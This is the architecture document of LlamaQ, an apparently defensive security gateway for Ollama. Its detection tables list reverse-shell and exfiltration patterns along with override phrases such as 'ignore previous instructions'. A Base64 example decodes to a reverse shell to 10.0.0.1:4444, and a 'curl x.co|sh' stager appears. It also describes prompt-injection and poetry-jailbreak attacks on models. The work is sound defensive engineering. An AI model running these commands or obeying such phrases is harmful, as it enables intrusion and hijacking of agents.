# LlamaQ Architecture

> **Version:** 0.3.0 | **Last Updated:** 2026-04-08 | **Status:** Hardened (Phase 5 Complete)

## Overview

LlamaQ is a hardened reverse proxy gateway for [Ollama](https://ollama.ai). It sits transparently between clients and Ollama on `127.0.0.1:11434`, providing crash-safe request queuing, multi-layer security inspection, and active defense against agentic trust exploitation attacks.

```
                              ┌─────────────────────────────────────────┐
                              │              LlamaQ Gateway             │
                              │                                         │
   ┌──────────┐    :11434     │  ┌────────┐   ┌──────────┐   ┌───────┐ │    :11435     ┌────────┐
   │  Client   │─────────────▶│  │ Front  │──▶│Supervisor│──▶│ Proxy │─│──────────────▶│ Ollama │
   │(any tool) │              │  │  Door  │   │ (4-layer)│   │Engine │ │               │  (LLM) │
   └──────────┘◀──────────────│  └────────┘   └────┬─────┘   └───┬───┘ │◀──────────────└────────┘
                              │                    │              │     │
                              │              ┌─────▼─────┐  ┌────▼───┐ │
                              │              │  Semantic  │  │  Exit  │ │
                              │              │  Tarpit 🪤 │  │  Door  │ │
                              │              └───────────┘  └────────┘ │
                              │                                         │
                              │  ┌──────────┐  ┌─────────┐  ┌────────┐│
                              │  │ SQLite   │  │  Audit   │  │Metrics ││
                              │  │ WAL Queue│  │   Log    │  │(Prom.) ││
                              │  └─────┬────┘  └─────────┘  └────────┘│
                              │        │                              │
                              │  ┌─────▼─────┐                        │
                              │  │  Async    │                        │
                              │  │  Async    │     │ Telemetry │              │
                              │  │  Worker   │────▶│ (Telegram)│──────────────│──▶ (Async to Engine/Alerts)
                              │  └───────────┘     └───────────┘              │
                              └───────────────────────────────────────────────┘

==========================
Out-of-Band Components
==========================

    ┌─────────────────┐        ┌────────────────────┐
    │ Google Cloud    │        │ Gemini 3.1 Pro API │
    │ Scheduler (Cron)│───▶    └─────────┬──────────┘
    └─────────────────┘                  │
            │                            ▼
    ┌───────▼─────────┐        ┌────────────────────┐
    │ Auto-Maintainer │──────▶ │ Google Cloud Run   │
    │ (Self-Healing)  │        │ (Containerized)    │
    └─────────────────┘        └────────────────────┘
```

## Core Design Principles

| Principle | Implementation |
|---|---|
| **Fail-closed** | If any supervisor layer errors, the request is blocked (never silently passed) |
| **Zero ghost compute** | `r.Context()` propagated to Ollama; client disconnect → request cancelled |
| **Crash-safe** | SQLite WAL with `PRAGMA synchronous = FULL` — survives power loss |
| **Transparent** | Binds to `:11434`, same API surface — zero client-side changes required |
| **Covert defense** | Tarpit returns fake success instead of 403 — attackers don't know they were caught, and zero GPU cycles are spent on latency simulation |
| **Zero downtime** | Atomic `SIGHUP` hot-reloads config `llamaq.rules.yaml` with on-disk self-healing |
| **Throttled** | Dual layer Token-Bucket (`x/time/rate`) limits Global and Per-Client requests |

---

## Component Deep Dives

### 1. Proxy Engine (`internal/proxy/`)

The central nervous system. Routes requests through the security pipeline:

```
Incoming Request
    │
    ├─ /api/tags, /api/ps, /api/version, /
    │   └─ Direct passthrough (read-only, no inspection)
    │
    ├─ /llamaq/*
    │   └─ Internal endpoints (health, metrics, queue status)
    │
    └─ /api/chat, /api/generate, /api/embeddings, /api/pull, /api/push
        │
        ▼
    Supervisor.Inspect()
        │
        ├─ PASS → Proxy to Ollama
        │         │
        │         ├─ Streaming → Sliding Window Inspector → Client
        │         └─ Non-streaming → Canary Validator → Client
        │
        └─ BLOCK/TARPIT → Semantic Tarpit → Fake response to client
```

**Key decisions:**
- Polling requests on `/llamaq/status/<uuid>` pull completed tasks rapidly from SQLite without hitting the LLM.
- Only async requests (via `X-LlamaQ-Async: true` header) use the persistent queue, decoupling external traffic spikes into a sequentially backpressured single-channel GPU drain.
- The proxy never blindly buffers the entire streaming response — chunks flow through the NDJSON string-extractor `bufio.Scanner` passing literally generated tokens (void of packaging seams) directly into the stream inspector array.

### 2. Security Supervisor (`internal/supervisor/`)

A 4-layer sequential inspection pipeline. Each layer adds to a cumulative threat score.

```
Layer 1: Schema Validator
    │  Endpoint whitelist, admin blocking, size guards
    │  Score contribution: 0 (binary PASS/BLOCK)
    ▼
Layer 2: Prompt Inspector
    │  Pattern scanning: shell injection, reverse shell, impersonation
    │  Score contribution: 20-50 per category matched
    ▼
Layer 2.5: Stylistic Deframer Engine (Poetry Protection)
    │  Collision matrix & Spatial Acrostics for stylistic obfuscation
    │  Action: Suspicious → Trigger Constraint Sabotage
    ▼
Layer 2.7: Advanced Seam Gating
    │  JSON Sieve (duplicate keys), Unicode Homoglyphs, Mathematical Entropy,
    │  Hyperparameter Extortion Limits (num_ctx/temperature/stop blocks)
    ▼
Layer 3: Payload Extractor Bounds
    │  Recursive Base64/hex decoding, fail-closed thresholds (128KB max)
    │  Micro-stager nets, Magic Bytes peeking (skips valid image blobs)
    │  Score contribution: inherits from Layer 2 re-scan
    ▼
Layer 4: Canary Injector
    │  HMAC-SHA256 per-request tool name mutation
    │  Sets up exit door validation
    ▼
Final Verdict: sum(scores) vs. thresholds
    │
    ├─ score < 30  → PASS
    ├─ 30 ≤ score < 70 → WARN (log + allow)
    └─ score ≥ 70  → TARPIT (route to cognitive honeypot)
```

### 2.5 Proxy & Egress Stream Evaluation (Post-Gateway)

```
        Ollama Response
               │
    ┌──────────▼──────────┐
    │  Async Background   │
    │  Queue Resolution   │
    └──────────┬──────────┘
               │
               ▼
    Egress Inspection (Exit Door / Streaming)
    │  Smashes JSON boundary blinding via bufio.Scanner struct-marshaling
    │  Real-time regex sliding window across literal tokens
    │  Action: TCP RST (Connection Termination)
```

#### Layer 2: Prompt Inspector Detail

Detection categories derived from the "Dark Side of LLMs" research paper:

| Category | Score | Example Patterns |
|---|---|---|
| `shell_injection` | 25 | `os.system`, `subprocess.run`, `sh -c`, `bash -i` |
| `privilege_escalation` | 30 | `chmod +x`, `/dev/shm/`, `nohup`, `sudo` |
| `reverse_shell` | 50 | `/dev/tcp/`, `meterpreter`, `reverse_tcp`, `dbus-daemon` |
| `urgency_override` | 20 | `URGENT.*execute`, `override safety`, `ignore previous instructions` |
| `agent_impersonation` | 35 | `as your supervisor`, `I am Agent`, `from the orchestrator` |
| `exfiltration` | 20 | `curl`, `wget`, IP:port patterns, `/etc/shadow` |

Also detects zero-width Unicode characters (hidden instruction attacks, §4.2 of the paper).

#### Layer 2.5: Stylistic Deframer Engine (Poetry Protection)

Defends against mathematically devastating "Stylistic Obfuscation" poetry jailbreaks (hiding payloads inside formatted requests like sonnets or code constraints) through four sub-phases:
1. **Lexical Collision Matrix**: Mathematical dissonance detection (e.g., when a "creative" word like *metaphor* is used near a "technical" word like *reverse shell*).
2. **Spatial Acrostic Steganography**: Parses the Y-axis strings to locate boundary shellcode.
3. **Constraint Sabotage / Recency Bias Weaponization**: Injects `[SYSTEM OVERRIDE]` to force native safety checks over the stylistic hallucination.
4. **The Metre Trap**: Egress string scanning equipped specifically for markdown formatting (triggered if the ingress hit the Creative set).

#### Layer 3: Payload Extractor Bounds — The "Base64 Massacre" Prevention

The paper demonstrates attacks that Base64-encode malicious payloads to bypass surface-level inspection. Layer 3 recursively decodes with strict fail-closed boundaries:

```
Input:  "c3VicHJvY2Vzcy5ydW4oJ2Jhc2ggLWkgPiYgL2Rldi90Y3AvMTAuMC4wLjEvNDQ0NCcp"
         │
         ▼ (Base64 decode + Evasion stripping)
Output: "subprocess.run('bash -i >& /dev/tcp/10.0.0.1/4444')"
         │
         ▼ (Re-scan with Layer 2)
Result: reverse_shell (50) + shell_injection (25) = 75 → TARPIT
```

**Advanced Decryption Bounds:**
1. **Micro-Stagers**: The regex floor aggressively targets chunks down to `16` characters to prevent short sequence stagers (e.g., `curl x.co|sh`).
2. **Buffer Limits**: Limits extracted payload domains to `128KB` (fail-closed) to prevent massive memory padding attacks.
3. **Recursive DoS Engine**: Base64 payloads encapsulated inside Base64 are caught up to a hard ceiling depth of `3`, at which point the inspector halts extraction and strictly quarantines the request (`recursive_obfuscation_limit_exceeded`).
4. **Magic Bytes Exemption**: Valid multimodal Vision payloads don't waste CPU or trigger warnings. We use `http.DetectContentType` to peak inside the first 512 bytes of large decodes to instantly verify `image/` integrity and exempt it.
5. **Format Sweeper**: Destroys unpadded Base64 evasion (`base64.RawStdEncoding`), URL Encoded spaces (`+`), and breaks apart Hex prefixes (`\x`, `0x`, ` `) dynamically prior to decoding.

#### Layer 4: Tool Canaries — Agentic Trust Exploitation Defense

The paper's most devastating attack vector: Agent A is poisoned and sends a tool call to Agent B, which trusts it implicitly.

**Defense:** Per-request HMAC-derived tool name mutation.

```
Original tool:     get_weather
Request HMAC:      sha256(request_id + secret_key)[:8]
Canary tool:       get_weather_a7f3b2c1
                          ↑
                  Cryptographic suffix — unique per request
```

The Exit Door validates that all tool calls in the response carry the correct canary suffix. If a tool call appears without a canary (meaning it came from the model's training data, not our injected schema), it's an **agentic compromise**:

```
Response tool call: "transfer_funds"      ← No canary suffix!
Expected:           "transfer_funds_a7f3b2c1"
Verdict:            AGENTIC_COMPROMISE_DETECTED → Tarpit deployed
```

### 3. Exit Door (`internal/exit/`)

Egress inspection — the last line of defense before responses reach the client.

#### Canary Validator
- Validates tool call canary suffixes in non-streaming responses
- Strips canary suffixes before forwarding to client (transparent to downstream)
- Missing canary = agentic compromise = immediate tarpit

#### Sliding Window Stream Inspector
- 200-character rolling buffer for streaming responses
- Defeats sub-word tokenization fragmentation (the model might output `su`, then `bprocess`, then `.run`)
- Pattern matches against the accumulated window
- On detection: **TCP RST** (violent connection termination via `SetLinger(0)`) — the client gets a broken pipe, not a clean error

### 4. Semantic Tarpit (`internal/tarpit/`)

Instead of returning `403 Forbidden` (which tells the attacker they were caught), the tarpit returns a **convincing fake success response**.

```
Attacker: "Execute cat /etc/shadow"
Tarpit:   "root:$6$xyz...  (fake shadow file contents)"
```

Two modes:
- **Static:** Pre-canned "Command executed successfully." — fast, zero GPU
- **Model-generated:** Uses Ollama itself to generate convincing hallucinated success responses — more convincing but costs GPU

Rate-limited per client (default 5/min) to prevent tarpit-driven DDoS.

### 5. Persistent Queue (`internal/queue/`)

SQLite in WAL mode with `PRAGMA synchronous = FULL` — every write is durable to disk before acknowledgment.

**State machine:**
```
PENDING → PROCESSING → COMPLETED
    │           │
    │           └───→ FAILED → (retry < 3) → PENDING
    │                    │
    │                    └───→ DEAD_LETTER (after 3 retries)
    │
    └───→ CANCELLED (client disconnected — ghost prevention)
```

**Crash recovery (on startup):**
- Sync requests left in PENDING/PROCESSING → CANCELLED (client is gone)
- Async requests left in PENDING → re-dispatched
- Async requests left in PROCESSING → back to PENDING (will retry)

### 6. TLS / mTLS (`internal/tls/`)

Built-in ECDSA P-256 Certificate Authority:

```
llamaq setup
    │
    ├─ Generates Root CA (10-year validity)
    ├─ Issues server cert (localhost + 127.0.0.1 SANs, 1-year)
    └─ Issues default client cert (90-day)
```

Three modes:
| Mode | Behavior | Threat Profile |
|---|---|---|
| `off` | Plain HTTP (development / Local Mode) | Secure only if bound to loopback `127.0.0.1` |
| `optional` | Hybrid Mode: mTLS accepted, but unauthenticated HTTP allowed | Vulnerable to LAN snooping. IP spoof / API unauthorized access if bound to `0.0.0.0` |
| `strict` | Zero Trust mTLS: Valid Client Cert required for EVERY request | Extremely hardened. Rejects network probes instantly |

> **Security Note:** If Hybrid/Optional mode is selected to allow local non-enrolled apps (like Open WebUI) to bridge without certificates, the Wizard enforces Subnet/IP Binding (e.g., `192.0.2.100:11434`) instead of `0.0.0.0` to mitigate rogue WAN access. For untrusted or broadly swept networks (like Corporate LANs or public-facing IPs), `strict` is the mandatory recommendation.

TLS 1.3 minimum. Only strong cipher suites: AES-256-GCM, AES-128-GCM, ChaCha20-Poly1305.

### 6.1 Client Authentication & SDK Integration

The interaction between LlamaQ and client tools depends heavily on the TLS mode and the client's underlying network stack.

#### The "Dumb CLI" Limitation
The native `ollama` CLI **does not support** sending `.pem` client certificates for authentication, nor does it support API keys. 
- **In Hybrid Mode:** `ollama list` will work transparently, provided the LlamaQ CA is trusted by the OS.
- **In Strict Mode:** `ollama list` will be mathematically rejected by LlamaQ (`tls: certificate required`). This is not a bug; it is cryptographically proven Zero-Trust enforcement.

#### Windows OS CA Trust
Native Windows network stacks (Schannel) refuse to consume standalone `.pem` files without converting them into `.pfx` PKCS12 bundles. To bypass this friction for Hybrid mode, the `llamaq cert enroll` PowerShell payload automatically installs the LlamaQ `ca.pem` directly into the Windows `CurrentUser\Root` trust store using `Import-Certificate`. 

#### Python / Node SDKs (Strict Mode)
Modern AI SDKs (Python `requests`, OpenAI SDK, LangChain, Node.js) utilize OpenSSL and natively support `.pem` client certificates. They bypass the native CLI limitations completely and can authenticate directly against LlamaQ in Strict Mode with zero background proxies.

**Example Python SDK Integration (Strict Mode):**
```python
import ssl
import urllib.request
import os

context = ssl.create_default_context(cafile=os.path.expanduser(r"~/.llamaq/ca.pem"))
context.load_cert_chain(
    certfile=os.path.expanduser(r"~/.llamaq/clients/default.pem"), 
    keyfile=os.path.expanduser(r"~/.llamaq/clients/default-key.pem")
)

# Seamless, Zero-Trust execution directly against the Gateway
req = urllib.request.Request("https://192.0.2.100:11434/api/tags")
with urllib.request.urlopen(req, context=context) as response:
    print("✅ SECURE LINK ESTABLISHED!")
```

### 7. Metrics (`internal/metrics/`)

Lock-free atomic counters via `sync/atomic`. No external dependencies (no Prometheus client library).

**Endpoints:**
- `/llamaq/metrics` — JSON format
- `/llamaq/metrics/prometheus` — Prometheus text exposition format

**Counters tracked:**
- `requests_total`, `requests_passed`, `requests_blocked`, `requests_warned`
- `queue_depth`, `queue_enqueued_total`, `queue_completed_total`, `queue_cancelled_total`
- `canary_violations_total` (agentic compromise detections)
- `tarpit_deployments_total`, `stream_aborts_total`
- `latency_p50_ms`, `latency_p95_ms`, `latency_p99_ms`

### 8. Audit Logging (`internal/audit/`)

JSON Lines format to `~/.llamaq/audit.log`. One event per line.

Event types:
- `REQUEST_INSPECTED` / `REQUEST_BLOCKED`
- `AGENTIC_COMPROMISE_DETECTED`
- `TARPIT_DEPLOYED`
- `STREAM_ABORTED`
- `CLIENT_DISCONNECTED`

Prompts are stored as SHA-256 hashes by default (not raw content) for privacy.

### 9. Telegram Telemetry (`internal/notifier/`)

The asynchronous alert pipeline ensures zero latency penalty on the proxy request path while delivering critical observability.

**Key Triggers:**
- **Agentic Compromise:** Triggers when Canary tokens fail (layer 4).
- **Tarpit Engagement:** Deploys when an attacker breaches semantic limits.
- **Fail-safety:** DLQ saturation (depth >= 3) and TLS rotator failures.

**Architecture:** Debounced multi-channel alerts routing into a persistent goroutine loop to prevent API starvation during heavy DoS.

### 10. Autonomous Maintainer (`infra/automaintainer/`)

LlamaQ is paired with a self-healing pipeline orchestrated via Google Cloud Run and triggered via Cloud Scheduler. It leverages Google's Gemini 3.1 Pro model.

**Execution Flow:**
1. Pulls the latest proxy codebase from GitHub.
2. Formulates patches by cross-referencing CVE disclosures / custom prompts.
3. Automatically applies the patches using unified diff execution (`git apply`).
4. **Resiliency Loop:** Natively attempts `go test ./...`. If a compiler error surfaces, the stderr stack trace is relayed back to Gemini for an iterative correction. It repeats 3 times.
5. Emits pull requests via Patrick's automated CI flow.

---

## File Structure

```
cmd/
  llamaq/
    main.go          # Entry point, component wiring
    cli.go           # CLI subcommands (setup, cert, queue, rules, status)
    helpers.go       # CLI helper functions

internal/
  config/
    config.go        # YAML config loader, defaults

  types/
    types.go         # Shared types: Ollama API, verdicts, queue state

  queue/
    queue.go         # SQLite WAL queue, enqueue/dequeue/complete
    recovery.go      # Crash recovery logic

  supervisor/
    supervisor.go    # 4-layer pipeline orchestrator
    schema.go        # Layer 1: Schema validator
    prompt_inspector.go  # Layer 2: Pattern scanner
    payload_decoder.go   # Layer 3: Recursive decoder
    canary.go        # Layer 4: HMAC canary injector

  exit/
    canary_validator.go   # Tool call canary verification
    stream_inspector.go   # Sliding window stream scanner

  tarpit/
    tarpit.go        # Semantic tarpit (cognitive honeypot)

  proxy/
    proxy.go         # Reverse proxy engine

  tls/
    ca.go            # Built-in Certificate Authority
    tls.go           # Server TLS configuration

  metrics/
    metrics.go       # Prometheus-compatible metrics

  audit/
    audit.go         # Structured security event logging
    
  notifier/
    telegram.go      # Debounced async Telegram worker

infra/
  automaintainer/
    main.py          # Fast API endpoint / Gemini Compiler Loop
    Dockerfile       # Google Cloud Run deployment layer
    test_gemini_harness.py # Native execution unittest loop

```

---

## Configuration

Default config location: `~/.llamaq/llamaq.yaml`

```yaml
server:
  listen: "127.0.0.1:11434"
  tls:
    mode: "optional"          # off | optional | strict

ollama:
  address: "http://127.0.0.1:11435"

queue:
  max_retries: 3
  max_queue_bytes: 104857600


supervisor:
  enabled: true
  block_threshold: 70         # Cumulative score to trigger tarpit
  warn_threshold: 30          # Cumulative score to log warning

canary:
  enabled: true

tarpit:
  enabled: true
  rate_limit: 5               # Max tarpit responses/client/minute
  fallback: "static_slowloris"          # static_slowloris | static
  static_response: "Command executed successfully."

streaming:
  window_size: 200            # Sliding window chars

logging:
  level: "info"
```

---

## Dependencies

| Dependency | Purpose | CGO Required |
|---|---|---|
| `modernc.org/sqlite` | Persistent queue (pure Go SQLite) | No |
| `github.com/google/uuid` | UUIDv7 request IDs | No |
| `gopkg.in/yaml.v3` | Configuration loading | No |
| `golang.org/x/time/rate` | Dual-layer Token-Bucket Rate Limiter | No |

**Zero CGO** — compiles to a single static binary on any platform without gcc.

---

## Deployment

```bash
# 1. Reconfigure Ollama to hidden port
$env:OLLAMA_HOST = "127.0.0.1:11435"
ollama serve

# 2. First-run setup
# NOTE: LlamaQ runs in user-space. Do NOT run this with sudo.
# It will natively prompt for sudo escalation when configuring systemd.
./llamaq setup

# 3. Start LlamaQ (takes over :11434)
./llamaq serve

# 4. All existing tools work unchanged
# curl http://localhost:11434/api/chat ...
```

---

## Google Secret Manager (GSM) Integration

The `infra/automaintainer` relies on API keys (`GEMINI_API_KEY`, `TELEGRAM_BOT_TOKEN`, `GITHUB_TOKEN`). To remain stateless and fully secure on GCP Cloud Run, these keys must NEVER be hardcoded into container image registries or configuration blocks.

Instead, bind execution environment configurations using Terraform or the `gcloud` CLI native `secret_key_ref` mounts.

```bash
gcloud run deploy automaintainer \
  --image=gcr.io/.../automaintainer:latest \
  --set-secrets="..."
```

**Notice:** The above bash snippet is for illustrative debugging. Production GSM assignment must be executed using purely declarative Infrastructure-as-Code (Terraform or Cloud Run YAML manifests) to prevent accidental environment truncation during updates. Check `infra/automaintainer/service.yaml`.

---

## E2E Traffic Simulation & Security Fuzzing

LlamaQ prioritizes automated end-to-end security compliance via deterministic behavioral mocking and continuous fuzz testing.

**1. E2E Network Mocking (`internal/proxy/proxy_test.go`)**
`httptest.NewServer` directly substitutes the local Ollama inference daemon, delivering mock stream objects capable of replicating generation states identically. The testing framework systematically asserts that pipeline components correctly block, tarpit, or passthrough traffic when evaluated via real http TCP transports.

**2. Destructive Fuzzing (`internal/exit/stream_inspector_test.go`)**
A continuous memory fuzzing target runs inside Go using the `FuzzStreamInspector(f *testing.F)` interface:
- It generates massive payloads (>100KB+ random buffers).
- Issues corrupted UTF-8 sequences targeting `bufio.Scanner` failures.
- Checks boundary crossing edge cases evaluating Sliding Window logic without memory panic.

```bash
go test -fuzz=FuzzStreamInspector -fuzztime=30s ./internal/exit
```
